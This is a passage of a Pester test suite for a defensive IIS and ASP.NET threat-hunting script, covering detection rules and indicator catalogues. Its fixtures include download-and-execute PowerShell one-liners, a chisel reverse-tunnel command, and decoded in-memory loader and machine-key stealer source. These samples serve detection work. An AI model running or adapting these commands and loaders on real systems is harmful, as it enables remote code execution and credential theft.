            $x = '<configuration><system.webServer><handlers><add name="PageHandlerFactory-Integrated" path="*.aspx" verb="GET,HEAD,POST,DEBUG" type="System.Web.UI.PageHandlerFactory" /></handlers></system.webServer><system.web><compilation><buildProviders><add extension=".aspx" type="System.Web.Compilation.PageBuildProvider" /></buildProviders></compilation></system.web></configuration>'
            @(Get-IisConfigTampering $x $true).Count | Should -Be 0
        }
    }

    Context 'NEM-HTTP-010: HTTP status 888 (Acronis TRU)' {
        BeforeAll {
            function Rec888([string]$Status) { [pscustomobject]@{ UriStem = '/index.html'; UriQuery = ''; UserAgent = ''; HttpStatus = $Status } }
        }
        It 'flags a reply with status 888' {
            $m = @(Invoke-NemRules (Rec888 '888') | Where-Object RuleId -eq 'NEM-HTTP-010')
            $m.Count | Should -Be 1
            $m[0].Severity | Should -Be 'Medium'
        }
        It 'leaves status <Status> alone' -ForEach @(@{ Status = '200' }, @{ Status = '404' }, @{ Status = '8888' }, @{ Status = '' }) {
            @((Invoke-NemRules (Rec888 $Status)).RuleId) | Should -Not -Contain 'NEM-HTTP-010'
        }
        It 'keeps a status-888 line through the pre-check of the log pass' {
            $d = Join-Path $TestDrive 's888'; New-Item -ItemType Directory $d | Out-Null
            @(
                '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip sc-status sc-bytes'
                '2026-12-10 08:42:00 10.0.0.5 GET /index.html - 443 104.28.0.9 888 120'
            ) | Set-Content -LiteralPath (Join-Path $d 'u_ex261210.log')
            $Captured.Clear()
            Invoke-IisLogScan -Files @(Get-ChildItem -LiteralPath $d -File) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
            @($Captured | Where-Object RuleId -eq 'NEM-HTTP-010').Count | Should -Be 1
        }
    }

    Context 'catalogue additions' {
        It 'carries the new network indicators' {
            foreach ($ip in '198.211.104.54', '168.144.137.247', '45.3.54.103', '65.111.26.133', '79.133.42.141', '5.253.57.10',
                '89.180.86.231', '107.189.10.95', '134.122.137.20', '137.220.129.21', '137.220.137.164', '146.19.49.222', '178.128.254.135') {
                $IocIPs | Should -Contain $ip
            }
            $IocDomains | Should -Contain 'alphaprod.s3.amazonaws.com'
        }
        It 'carries the new file hashes' {
            foreach ($h in '651c19579d6448c72974c71e595fd5053e633a4fbd2cf03d8f6eb1814c51cc08', 'c172cb49d6d903249d222772f912abe5b8f0334d402eb0a7f8011ad4c949a7fe',
                '3203fba3bb9aae8e212b10dd67e6b03f1643ca4b27e6d4d16218a8f741ae0f3a', '475c79bf20db3c9e6d3b6c2ccbce8720b304ef02a6a590012e1b5dc475a1b9db',
                'e899643cefefa49c8f330231789a5372e4a0df767f4d080d00b6fdbe2df5a85f', '00f186ee65275a66cd079f4e887f557bedee2898cc7efc5840c62f7bd077557c') {
                $IocHashes.ContainsKey($h) | Should -BeTrue -Because $h
            }
        }
        It 'keeps the probe-only HoneyLabs and Field Effect senders on the shared-infrastructure list' {
            foreach ($ip in '146.19.49.222', '178.128.254.135', '159.223.237.211') { $SharedInfraIPs | Should -Contain $ip }
        }
    }
}

Describe '2.9.0 source refresh' {
    BeforeAll {
        $script:Q1 = [string][char]0x201C; $script:Q2 = [string][char]0x201D; $script:LS = [string][char]0x2028
        # Generated VB source as ASP.NET writes it: the request path goes into #ExternalSource unescaped.
        function New-GeneratedVb([string]$Code, [string]$Carrier) {
            "#ExternalSource(`"/(X(A))/:$Q2,1)$LS$Code$LS'cr4i/.../.../Windows/WinSxS/$Carrier/x/..`",1)`r`nPublic Class default_aspx`r`nEnd Class"
        }
        # The Sorry loader as Lupovis decoded it (2026-12-13): payload URL from a random header, Assembly.Load in memory.
        $script:SorryCode = ("#If n=0{0}End Sub{0}Shared Sub New{0}Dim u=HttpContext{0}.Current.Request{0}.Headers({1}X-EJQTGQ{2}){0}" +
            "Dim I=New System.Net{0}.WebClient(){0}.DownloadData(u){0}System.Reflection{0}.Assembly.Load(I){0}.CreateInstance({1}D{2}){0}" +
            "End Sub{0}Sub P(__ctrl){0}#Const n=1{0}#End If") -f $LS, $Q1, $Q2
        # The SharePoint machine-key stealer (Lupovis, 2026-12-11): C# from the request body, compiled in memory.
        $script:KeyStealerCode = ("#If P=0{0}Call New Microsoft.CSharp{0}.CSharpCodeProvider(){0}.CompileAssemblyFromSource({0}" +
            "New CodeDom.Compiler{0}.CompilerParameters With{0}{{.GenerateInMemory=True}},{0}HttpContext.Current{0}.Request(0)){0}" +
            ".CompiledAssembly{0}.CreateInstance({1}E{2}){0}#Const P=1{0}#EndIf") -f $LS, $Q1, $Q2
        $script:Webadmin = 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_1/default.aspx'
        $script:RdWebPart = 'amd64_tsportalwebpart_31bf3856ad364e35_10.0.17763.1_none_255bdc0b47c49755/Default.aspx'
        $script:RdWebFeed = 'amd64_tsportalwebfeed_31bf3856ad364e35_10.0.17763.1_none_1/WebFeed.aspx'
    }

    Context 'exploit code in the ASP.NET compile cache: loaders that skip the published PoC shape (Lupovis)' {
        It 'finds the Sorry loader in generated VB source (<Enc>, <Case>)' -ForEach @(
            @{ Enc = 'UTF8'; Case = 'Web Site Administration Tool page'; Page = 'Webadmin' }
            @{ Enc = 'Unicode'; Case = 'Web Site Administration Tool page'; Page = 'Webadmin' }
            @{ Enc = 'UTF8'; Case = 'RD Web Access web part'; Page = 'RdWebPart' }
            @{ Enc = 'UTF8'; Case = 'RD Web Access feed'; Page = 'RdWebFeed' }
        ) {
            $vb = New-GeneratedVb $SorryCode (Get-Variable -Name $Page -ValueOnly)
            Test-BreakoutSource ([Text.Encoding]::$Enc.GetBytes($vb)) | Should -BeTrue
        }
        It 'finds the SharePoint machine-key stealer in generated VB source' {
            Test-BreakoutSource ([Text.Encoding]::UTF8.GetBytes((New-GeneratedVb $KeyStealerCode $Webadmin))) | Should -BeTrue
        }
        It 'still needs the repair statements, the carrier page and the line separator: <Case>' -ForEach @(
            @{ Case = 'one repair statement'; Text = { (New-GeneratedVb $SorryCode $Webadmin).Replace('#If n=0', '').Replace('Sub P(__ctrl)', '').Replace('#Const n=1', '') } }
            @{ Case = 'no carrier page'; Text = { (New-GeneratedVb $SorryCode $Webadmin).Replace('Windows/WinSxS/', 'inetpub/') } }   # 2.13.0: any WinSxS page is a carrier
            @{ Case = 'no line separator'; Text = { (New-GeneratedVb $SorryCode $Webadmin).Replace($LS, ' ') } }
            @{ Case = 'no payload'; Text = { (New-GeneratedVb $SorryCode $Webadmin).Replace('Shared Sub New', 'Sub X') } }
        ) {
            Test-BreakoutSource ([Text.Encoding]::UTF8.GetBytes((& $Text))) | Should -BeFalse
        }
        It 'also sees the Sorry loader in the virtualPath of a .compiled record' {
            $vp = "/(X(A))/:$Q2,1)$LS#If n=0${LS}End Sub${LS}Shared Sub New${LS}Dim u=HttpContext$LS.Current.Request"
            @(Get-CompiledBreakout "<preserve resultType=`"3`" virtualPath=`"$vp`" hash=`"1`" />")[0] | Should -Be 'VB directive closure and line break in virtualPath'
        }
        It 'reads event 4663 for any WinSxS page the loaders compile: <Obj> is <Hit>' -ForEach @(
            @{ Obj = 'C:\Windows\WinSxS\amd64_tsportalwebfeed_31bf3856ad364e35_10.0.17763.1_none_1\WebFeed.aspx'; Hit = $true }
            @{ Obj = 'C:\Windows\WinSxS\amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_1\default.aspx'; Hit = $true }
            @{ Obj = 'C:\Windows\WinSxS\amd64_microsoft-windows-x\readme.txt'; Hit = $false }
            @{ Obj = 'C:\inetpub\wwwroot\WebFeed.aspx'; Hit = $false }
        ) {
            Test-CarrierRead4663 @{ ProcessName = 'C:\Windows\System32\inetsrv\w3wp.exe'; ObjectName = $Obj; AccessList = '%%4416' } | Should -Be $Hit
        }
    }

    Context 'IIS log: in-memory C# compilation and CVE-2026-105519' {
        It 'reports CSharpCodeProvider in the URL as VB source (<Text>)' -ForEach @(
            @{ Text = 'POST /_layouts/15/A%22,1)%E2%80%A8Call%20New%20Microsoft.CSharp.CSharpCodeProvider().CompileAssemblyFromSource(x) - 443' }
            @{ Text = 'POST /_layouts/15/A.CompileAssemblyFromSource(p) - 443' }
        ) {
            $p = $LogPatterns['VB source in the URL']
            $p.Sev | Should -Be 'Medium'
            $Text | Should -Match $p.Rx
        }
        It 'leaves an ordinary SharePoint request alone' {
            'GET /_layouts/15/start.aspx - 443' | Should -Not -Match $LogPatterns['VB source in the URL'].Rx
        }
        It "flags Microsoft's published CVE-2026-105519 request with NEM-HTTP-004" {
            $rec = [pscustomobject]@{ UriStem = '/app/(X(A))/secret/h.ashx/AAAA/..'; UriQuery = '\..\AAAA\WebResource.axd?id=7'; UserAgent = ''; HttpStatus = '200' }
            @((Invoke-NemRules $rec).RuleId) | Should -Contain 'NEM-HTTP-004'
        }
    }

    Context 'command lines, tasks, services and Run values' {
        It 'finds <Text>' -ForEach @(
            @{ Text = 'GET https://cdn.example.net:57289/Swagger/DoFor/ver2/v1.86/cloud/NIX352Y' }
            @{ Text = 'GET https://cdn.example.net:57091/Swagger/Recite/ver2/v10.55/cloud/IS2B9U' }
            @{ Text = 'powershell -c "iwr https://28ky.co/ins.txt -OutFile $env:TEMP\int.ps1; & $env:TEMP\int.ps1"' }
            @{ Text = 'C:\Windows\Temp\svchost.exe --supervise' }
            @{ Text = 'Invoke-WebRequest https://relay.example.net/nc.ps1 -Headers @{ "X-Nemesis-Token" = "t" }' }
            @{ Text = 'C:\inetpub\wwwroot\chisel.exe client 203.0.113.7:8443 R:socks' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'leaves <Text> alone' -ForEach @(
            @{ Text = 'GET https://api.example.net/swagger/index.html' }
            @{ Text = 'C:\Windows\System32\svchost.exe -k netsvcs -p' }
            @{ Text = 'ssh -D 1080 user@host # socks proxy' }
        ) {
            Test-CmdIoc $Text | Should -BeFalse
        }
        It 'rates the task <Name> as <Sev>' -ForEach @(
            @{ Name = '\SysSh2'; Sev = 'High' }
            @{ Name = '\CredHunt'; Sev = 'Medium' }
            @{ Name = '\ScanNet'; Sev = 'Medium' }
            @{ Name = '\CRED3'; Sev = 'Medium' }
            @{ Name = '\CRED6'; Sev = 'Medium' }
            @{ Name = '\UPLOAD1'; Sev = 'Medium' }
            @{ Name = 'W1'; Sev = 'Medium' }
        ) {
            Get-IocTaskSeverity $Name | Should -Be $Sev
        }
        It 'leaves the task <Name> alone' -ForEach @(
            @{ Name = '\CRED7' }; @{ Name = '\SysSh' }; @{ Name = '\Microsoft\Windows\Scan\ScanNetwork' }
        ) {
            Get-IocTaskSeverity $Name | Should -BeNullOrEmpty
        }
        It 'names a service <Name> as the operator pattern: <Hit>' -ForEach @(
            @{ Name = 'zc20261210113045'; Hit = $true }
            @{ Name = 'zc12345678901234567'; Hit = $true }
            @{ Name = 'zc1234'; Hit = $false }
            @{ Name = 'zcsvc'; Hit = $false }
            @{ Name = 'xzc20261210113045'; Hit = $false }
        ) {
            Test-OperatorServiceName $Name | Should -Be $Hit
        }
        It 'knows the GoogleUpdeter Run value (Datadog)' {
            $RunKeyIocNames | Should -Contain 'GoogleUpdeter'
        }
    }

    Context 'dropped files' {
        It 'rates C:\ProgramData\windows-check-tools.exe as Medium (Datadog)' {
            (Get-DropArtifact 'C:\ProgramData\windows-check-tools.exe').Sev | Should -Be 'Medium'
            Get-DropArtifact 'C:\Program Files\Vendor\windows-check-tools.exe' | Should -BeNullOrEmpty
        }
        It 'names the single-vendor temp file <Name>: <Hit>' -ForEach @(
            @{ Name = 'cs_sync.exe'; Hit = $true }; @{ Name = 'zcs.exe'; Hit = $true }; @{ Name = 'recon2.bat'; Hit = $true }
            @{ Name = 'zcj_sam.hiv'; Hit = $true }; @{ Name = 'zcj_sys.hiv'; Hit = $true }; @{ Name = 'deliver.out'; Hit = $true }
            @{ Name = 'srv.bin'; Hit = $true }; @{ Name = 'ps64.exe'; Hit = $true }; @{ Name = 'up2.ps1'; Hit = $true }
            @{ Name = 'cred3.ps1'; Hit = $true }; @{ Name = 'collect2.ps1'; Hit = $true }
            @{ Name = 'cred.ps1'; Hit = $false }; @{ Name = 'recon.bat'; Hit = $false }; @{ Name = 'server.bin'; Hit = $false }
            @{ Name = 'cs_sync.exe.config'; Hit = $false }
        ) {
            $Name -match $TempNameMediumRx | Should -Be $Hit
        }
        It 'keeps the single-vendor names out of the High temp list' {
            foreach ($n in 'cs_sync.exe', 'ps64.exe', 'cred3.ps1') { $n -match $TempNameRegex | Should -BeFalse }
        }
    }

    Context 'web shells and logged headers (Lupovis, SOCRadar)' {
        It 'rates the shell name <Name> as single-vendor (Medium): <Hit>' -ForEach @(
            @{ Name = 'nx.aspx'; Hit = $true }; @{ Name = 'nx.php'; Hit = $true }; @{ Name = 'Nxploited.aspx'; Hit = $true }
            @{ Name = 'z1.aspx'; Hit = $true }; @{ Name = 'z9.aspx'; Hit = $true }; @{ Name = 'payload.aspx'; Hit = $true }
            @{ Name = 'cache_y3rso1.aspx'; Hit = $true }
            @{ Name = 'z10.aspx'; Hit = $false }; @{ Name = 'nx2.aspx'; Hit = $false }; @{ Name = 'payloads.aspx'; Hit = $false }
            @{ Name = 'z.aspx'; Hit = $false }; @{ Name = 'cache.aspx'; Hit = $false }
        ) {
            $Name -match $ReportedShellNameRx | Should -Be $Hit
        }
        It 'reports a request for <Path> as a single-vendor shell' -ForEach @(
            @{ Path = '/nx.aspx c=hostname' }; @{ Path = '/z3.aspx -' }; @{ Path = '/cache_y3rso1.aspx -' }
        ) {
            "2026-12-10 16:49:31 10.0.0.5 GET $Path 443 - 45.138.12.45 - 404" | Should -Match $LogPatterns['Reported web shell request (single vendor)'].Rx
        }
        It 'reads the header <H> when the site logs it' -ForEach @(
            @{ H = 'x-nxd' }; @{ H = 'sc(x-nxd)' }
            @{ H = 'x-nmsx' }; @{ H = 'sc(x-nmsx)' }; @{ H = 'x-k' }; @{ H = 'cs(x-k)' }; @{ H = 'x-op' }; @{ H = 'cs(x-op)' }
            @{ H = 'x-exe' }; @{ H = 'cs(x-exe)' }; @{ H = 'x-args' }; @{ H = 'cs(x-args)' }; @{ H = 'x-dst' }; @{ H = 'cs(x-dst)' }
        ) {
            $ImplantHeaderFields | Should -Contain $H
        }
    }

    Context 'worldwide pass: HarfangLab, Divert, NCSC-FI' {
        It 'finds <Text>' -ForEach @(
            @{ Text = 'powershell -w hid -c iex((iwr https://203.0.113.9/dl/credscan6.ps1).content)' }
            @{ Text = 'C:\ProgramData\dllhostx.exe 10.0.0.0/24' }
            @{ Text = 'cmd /c (echo ==SITES==&%windir%\system32\inetsrv\appcmd list sites)' }
            @{ Text = 'cmd /c (echo ##SYSINFO##&systeminfo) > C:\Windows\Temp\o_ab12cd.txt' }
            @{ Text = 'cmd /c whoami > C:\inetpub\wwwroot\nms3fa9c1.txt' }
            @{ Text = 'C:\Windows\Temp\lsass3.exe -c cfg.json' }
            @{ Text = 'C:\Users\Public\svcst2.exe' }
            @{ Text = 'C:\Users\Public\winlg5.exe' }
        ) {
            Test-CmdIoc $Text | Should -BeTrue
        }
        It 'leaves <Text> alone' -ForEach @(
            @{ Text = 'powershell -File C:\build\credscan.ps1' }
            @{ Text = 'C:\Windows\System32\lsass.exe' }
            @{ Text = 'C:\Windows\System32\dllhost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}' }
        ) {
            Test-CmdIoc $Text | Should -BeFalse
        }
        It 'names the command output file <Name> in a web root: <Hit>' -ForEach @(
            @{ Name = 'nms3fa9c1.txt'; Hit = $true }; @{ Name = 'nms20261210.txt'; Hit = $true }
            @{ Name = 'nms.txt'; Hit = $false }; @{ Name = 'nmsx.txt'; Hit = $false }; @{ Name = 'news.txt'; Hit = $false }
        ) {
            $Name -match $WebOutputNameRx | Should -Be $Hit
        }
        It 'still treats nms<hex>.txt in Temp as a known name' {
            'nms3fa9c1.txt' -match $TempNameRegex | Should -BeTrue
        }
        It 'reports a request that reads back nms<hex>.txt (Medium: the request alone, not a file on this server)' {
            $p = $LogPatterns['Command output read-back nms<hex>.txt']
            $p.Sev | Should -Be 'Medium'
            'GET /nms3fa9c1.txt - 80 - 203.0.113.7 - 200' | Should -Match $p.Rx
            'GET /news.txt - 80 - 203.0.113.7 - 200' | Should -Not -Match $p.Rx
        }
        It 'knows the NMS1 ransomware extension and the miner task (Divert)' {
            'invoice.pdf.nmss' -match $RansomExtRx | Should -BeTrue
            'notes.nms' -match $RansomExtRx | Should -BeFalse
            Get-IocTaskSeverity '\XMRIGM' | Should -Be 'High'
        }
        It 'reports a %u-encoded quote or comma in the URL path as Medium: <Text>' -ForEach @(
            @{ Text = 'GET /(X(A))/x%u0022,1)/a.aspx - 80' }; @{ Text = 'GET /(X(A))/x%u201d%uff0c1)/a.aspx - 80' }
        ) {
            $p = $LogPatterns['%u-encoded quote or comma in the URL path (NCSC-FI)']
            $p.Sev | Should -Be 'Medium'
            $Text | Should -Match $p.Rx
        }
        It 'leaves the same characters in a query string alone' {
            'GET /search.aspx q=%u0022word%uff0c 80' | Should -Not -Match $LogPatterns['%u-encoded quote or comma in the URL path (NCSC-FI)'].Rx
        }
    }

    Context 'catalogue additions' {
        It 'carries the new network indicators' {
            foreach ($ip in '179.236.99.85', '143.244.55.162', '206.119.184.30', '208.87.206.121', '143.198.171.155', '64.225.113.131',
                '176.65.149.159', '176.65.148.91', '45.138.12.45', '198.13.159.41', '20.127.97.15', '51.79.162.49', '167.104.103.8',
                '107.149.188.45', '113.20.3.196', '196.251.102.210', '48.102.239.2', '92.51.2.85', '51.146.240.30') {
                $IocIPs | Should -Contain $ip
            }
            foreach ($d in '28ky.co', 'recorde.nameresolve.online', 'ssl.aaaaaaaa.cyou', 'www.ll0c.top', 'c05.143-246-58-21.sslip.io', 'authshieldmax.com') { $IocDomains | Should -Contain $d }
        }
        It 'carries the new file hashes' {
            foreach ($h in '473d5386e2b6e22a2d718460dbcb33ae2b58e59864a7d2bec672be3d1f2fd2cf', 'c41c842d9797efa7f26197b5c878f4eaad740f32ec482c0822578a3b8f36c112',
                'f55da5a1644f748d0fe6b7ee101a81df3f6c061a6e45d887a31f0a33b3b2cb79', '5866f75eeba6aece778c04d0517264515d7cdb9c1add0dc5bfd27db1eb1aba06',
                '4d87be1ef0b2d4e54b5cb54a096c2825f1aac298b149787bb2ca8d8151354a62', '7fa20980ca4f347dd9eed3c34fd2d42cca60dc609196634d2f9868349d189fef',
                'fdc48c1d1af08eda61ea3a34151c16d6d15772ea56dbea88567f6201454ec2ad') {
                $IocHashes.ContainsKey($h) | Should -BeTrue -Because $h
            }
        }
        It 'keeps the probe-only senders on the shared-infrastructure list' {
            foreach ($ip in '58.151.88.135', '104.248.205.91', '206.189.14.15') { $SharedInfraIPs | Should -Contain $ip }
        }
    }
}

Describe '2.9.2 community post on r/threatintel' {
    It 'names the Temp file <Name> as a known loader name: <Hit>' -ForEach @(
        @{ Name = 'Chrome-2.exe'; Hit = $true }; @{ Name = 'Chrome-1.exe'; Hit = $true }; @{ Name = 'Chrome-111.exe'; Hit = $true }
        @{ Name = 'chrome.exe'; Hit = $false }; @{ Name = 'ChromeSetup.exe'; Hit = $false }; @{ Name = 'Chrome-2.exe.config'; Hit = $false }
    ) {
        $Name -match $TempNameRegex | Should -Be $Hit
    }
    It 'names the single-source Temp file <Name>: <Hit>' -ForEach @(
        @{ Name = 'recon.ps1'; Hit = $true }; @{ Name = 'recon.ps1.b64'; Hit = $true }; @{ Name = 'l4.status'; Hit = $true }
        @{ Name = 'l4.lock'; Hit = $true }; @{ Name = 'miner.version'; Hit = $true }; @{ Name = 'miner.log'; Hit = $true }
        @{ Name = 'recon.psm1'; Hit = $false }; @{ Name = 'myrecon.ps1'; Hit = $false }; @{ Name = 'l4.txt'; Hit = $false }
        @{ Name = 'miner.exe'; Hit = $false }
    ) {
        $Name -match $TempNameMediumRx | Should -Be $Hit
    }
    It 'keeps the single-source names out of the High temp list' {
        foreach ($n in 'recon.ps1', 'l4.status', 'miner.log') { $n -match $TempNameRegex | Should -BeFalse }
    }
    It 'finds the web root search through the app pool config' {
        Test-CmdIoc 'powershell -c "$c = Select-String -Path $env:APP_POOL_CONFIG -Pattern ''physicalPath=""([^""]+)""''"' | Should -BeTrue
    }
    It 'leaves <Text> alone' -ForEach @(
        @{ Text = 'powershell -c Get-Content $env:APP_POOL_CONFIG' }
        @{ Text = 'appcmd list vdir /text:physicalPath' }
    ) {
        Test-CmdIoc $Text | Should -BeFalse
    }
    It 'names <Name> as a lookalike of default.aspx: <Hit>' -ForEach @(
        @{ Name = 'defauIt.aspx'; Hit = $true }; @{ Name = 'DefauIt.aspx'; Hit = $true }
        @{ Name = 'default.aspx'; Hit = $false }; @{ Name = 'Default.aspx'; Hit = $false }; @{ Name = 'DEFAULT.ASPX'; Hit = $false }
        @{ Name = 'Index.aspx'; Hit = $false }
    ) {
        Test-LookalikePageName $Name | Should -Be $Hit
    }
    It 'checks every file in a web root for the lookalike name' {
        $Source | Should -Match 'Test-LookalikePageName \$f\.Name'
    }
    It 'carries the two hosts from the post and the Chrome-2.exe hash from the researcher report' {
        foreach ($d in 'kargotakibi.org', '59281edf.gosite-exo-hu.pages.dev') { $IocDomains | Should -Contain $d }
        $IocDomains | Should -Not -Contain 'pages.dev'
        $IocHashes.ContainsKey('ecd9d40e1e5c688c10058c0ca0a08cf1e6678084813683032d29e869341c2f51') | Should -BeTrue
    }
    It 'leaves the shared Cloudflare and AWS addresses from the post out' {
        foreach ($ip in '172.66.46.230', '13.224.235.22', '13.227.15.4', '52.92.2.170', '3.5.94.115') { $IocIPs | Should -Not -Contain $ip }
    }
}

Describe 'End to end: offline IIS log run' -Skip:($env:OS -ne 'Windows_NT') {
    BeforeAll {
        $script:E2E = Join-Path ([IO.Path]::GetTempPath()) ('vnh-e2e-' + [guid]::NewGuid().ToString('N'))
        $logs = Join-Path $E2E 'logs'
        New-Item -ItemType Directory -Path $logs -Force | Out-Null
        @(
            '#Software: Microsoft Internet Information Services 10.0'
            '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status sc-bytes time-taken'
            '2026-12-09 10:00:01 10.0.0.5 POST /default.aspx - 443 - 38.107.226.234 curl 200 0 0 5120 12'
            '2026-12-09 10:01:00 10.0.0.5 GET /index.html - 443 - 192.0.2.10 Mozilla 200 0 0 300 2'
        ) | Set-Content -LiteralPath (Join-Path $logs 'u_ex261209.log') -Encoding Ascii
        # Windows PowerShell 5.1 is the runtime the script is written for, also when Pester runs in PowerShell 7
        $ps = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
        function Invoke-Hunt([string]$Name, [string[]]$Extra) {
            $out = Join-Path $E2E $Name
            $lines = @(& $ps -NoProfile -ExecutionPolicy Bypass -File $ScriptPath -OnlyIisLogs -LogPath $logs -OutDir $out @Extra 2>$null)
            [pscustomobject]@{ Lines = $lines; Code = $LASTEXITCODE; Out = $out }
        }
        $script:Quiet = Invoke-Hunt 'quiet' @('-SummaryOnly', '-ExitCode', '-JsonLines')
        $script:Remed = Invoke-Hunt 'remed' @('-SummaryOnly', '-RemediationsExitCode')
        $script:Loud = Invoke-Hunt 'loud' @('-ExitCode')
    }
    AfterAll { Remove-Item -LiteralPath $E2E -Recurse -Force -ErrorAction SilentlyContinue }

    It 'writes only the summary line to standard output under -SummaryOnly' {
        $Quiet.Lines.Count | Should -Be 1
        $s = $Quiet.Lines[0] | ConvertFrom-Json
        $s.verdict | Should -Be 'Medium'   # requests from a listed address are attempts, not a compromise
        $s.attemptsOnly | Should -BeTrue
        $s.outcomeUnknown | Should -BeTrue  # logs only: the host was not checked
        $s.mode | Should -Be 'logsOnly'
        $Quiet.Code | Should -Be $s.exitCode
    }
    It 'still writes the CSV and JSON Lines reports under -SummaryOnly' {
        @(Get-ChildItem -LiteralPath $Quiet.Out -Filter '*.csv').Count | Should -Be 1
        @(Get-ChildItem -LiteralPath $Quiet.Out -Filter '*.jsonl').Count | Should -Be 1
    }
    It 'exits with 1 for a finding under -RemediationsExitCode, while the summary keeps the detailed code' {
        $Remed.Lines.Count | Should -Be 1
        ($Remed.Lines[0] | ConvertFrom-Json).exitCode | Should -Be 1
        $Remed.Code | Should -Be 1
    }
    It 'prints the console report without -SummaryOnly, with the summary as the last line' {
        $Loud.Lines.Count | Should -BeGreaterThan 10
        ($Loud.Lines[-1] | ConvertFrom-Json).exitCode | Should -Be $Loud.Code
    }
}

Describe 'Repository files' {
    It 'keeps every PowerShell file ASCII (Windows PowerShell 5.1 reads a file without a BOM as ANSI)' {
        $latin1 = [Text.Encoding]::GetEncoding(28591)
        $bad = @(Get-ChildItem -LiteralPath (Join-Path $PSScriptRoot '..') -Recurse -File |
                Where-Object { $_.Extension -in '.ps1', '.psd1', '.psm1' -and [IO.File]::ReadAllText($_.FullName, $latin1) -match '[^\x00-\x7F]' })
        $bad.Name | Should -BeNullOrEmpty
    }
    It 'gives CITATION.cff the version of the script' {
        $Source -match '(?m)^\$ScriptVersion = ''(\d+\.\d+\.\d+)''' | Should -BeTrue
        $v = [regex]::Escape($Matches[1])
        (Get-Content -LiteralPath (Join-Path $PSScriptRoot '..\CITATION.cff') -Raw) | Should -Match "(?m)^version: ""?$v""?\s*$"
    }
}

Describe '2.10.0 trustworthy verdicts' {
    BeforeAll {
        $script:H10 = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs(User-Agent) cs(Referer) sc-status sc-bytes'
        function New-Log10([string[]]$Lines, [string]$Name = 'u_ex261209.log') {
            $dir = Join-Path $TestDrive ('l10-' + [guid]::NewGuid().ToString('N'))
            New-Item -ItemType Directory -Path $dir | Out-Null
            $p = Join-Path $dir $Name
            [IO.File]::WriteAllLines($p, [string[]]$Lines)
            Get-Item -LiteralPath $p
        }
        function Invoke-Scan10([string[]]$Lines, $Staged = @(), [string]$Name = 'u_ex261209.log') {
            $script:Captured.Clear()
            [void](Invoke-IisLogScan -Files @(New-Log10 $Lines $Name) -Since ([datetime]'2026-12-01') -Staged $Staged)
            $script:Captured.ToArray()
        }
        function Line10([string]$Ip, [string]$Stem, [string]$Query = '-', [string]$Status = '200', [string]$Ua = 'Mozilla/5.0', [string]$Ref = '-') {
            "2026-12-09 10:00:01 10.0.0.5 GET $Stem $Query 443 $Ip $Ua $Ref $Status 500"
        }
        function Get-Type10($Row) { if ($Row.EvidenceType) { $Row.EvidenceType } else { Get-DefaultEvidenceType $Row.Check $Row.Severity } }
    }
    BeforeDiscovery {
        function Line10([string]$Ip, [string]$Stem, [string]$Query = '-', [string]$Status = '200', [string]$Ua = 'Mozilla/5.0', [string]$Ref = '-') {
            "2026-12-09 10:00:01 10.0.0.5 GET $Stem $Query 443 $Ip $Ua $Ref $Status 500"
        }
        $script:Quote = "/docs/Q4+$([char]0x201C)Final$([char]0x201D)+Report.pdf"
    }

    Context 'a request is not a compromise' {
        It 'gives no High, only Medium, for <Case>' -ForEach @(
            @{ Case = 'two scanner probes that got 404'; L = @((Line10 '198.51.100.20' '/x/Windows/WinSxS/amd64_aspnet_webadmin/default.aspx' '-' '404'), (Line10 '198.51.100.20' '/%E2%80%9C/x.aspx' '-' '404')) }
            @{ Case = 'a PDF name with typographic quotes'; L = @(Line10 '192.0.2.10' $Quote) }
            @{ Case = 'an application export named like command output'; L = @(Line10 '192.0.2.10' '/exports/o_202612.txt') }
            @{ Case = 'a health page named like a web shell'; L = @(Line10 '192.0.2.10' '/svc_status.aspx') }
            @{ Case = 'a search for HttpContext.Current'; L = @(Line10 '192.0.2.10' '/search.aspx' 'q=HttpContext.Current') }
            @{ Case = 'a calculated-output probe'; L = @(Line10 '203.0.113.9' '/x.aspx' 'p=Response.Write(12345678-1)') }
            @{ Case = 'a scanner-only listed address'; L = @(Line10 '34.101.232.26' '/') }
            @{ Case = 'a listed exploitation source'; L = @(Line10 '38.107.226.234' '/default.aspx') }
        ) {
            $f = Invoke-Scan10 (@($H10) + $L)
            @($f | Where-Object Severity -eq 'High').Count | Should -Be 0
            @($f | Where-Object Severity -eq 'Medium').Count | Should -BeGreaterThan 0
            @($f | Where-Object { $_.Severity -eq 'Medium' -and (Get-Type10 $_) -ne 'ExploitationAttempt' }).Count | Should -Be 0
        }
        It 'rates an HTTPERR line with an exploit path Medium' {
            $f = Invoke-Scan10 @('#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename',
                '2026-12-09 10:00:01 198.51.100.9 50000 10.0.0.5 80 HTTP/1.1 GET /x/WinSxS/y/default.aspx 400 1 BadRequest Pool') @() 'httperr1.log'
            @($f | Where-Object Severity -eq 'High').Count | Should -Be 0
            @($f | Where-Object { $_.Check -like 'IIS log: WinSxS*' -and $_.Severity -eq 'Medium' }).Count | Should -Be 1
        }
        It 'does not read the address and URL patterns in the Referer or User-Agent' {
            $f = Invoke-Scan10 @($H10, (Line10 '192.0.2.10' '/index.html' '-' '200' 'Mozilla/5.0+38.107.226.234' 'https://x.example/aspnet_webadmin/HttpContext.Current'))
            @($f | Where-Object Severity -ne 'Info').Count | Should -Be 0
        }
        It 'does not take a listed address in the query string for the client' {
            $f = Invoke-Scan10 @($H10, (Line10 '192.0.2.10' '/track' 'ip=38.107.226.234'))
            @($f | Where-Object Check -eq 'IIS log: Attacker IP (IoC)').Count | Should -Be 0
        }
        It 'finds a listed address in X-Forwarded-For, also when c-ip is public' {
            $f = Invoke-Scan10 @('#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status X-Forwarded-For', '2026-12-09 10:00:01 198.51.100.7 GET /index.html - 200 38.107.226.234')
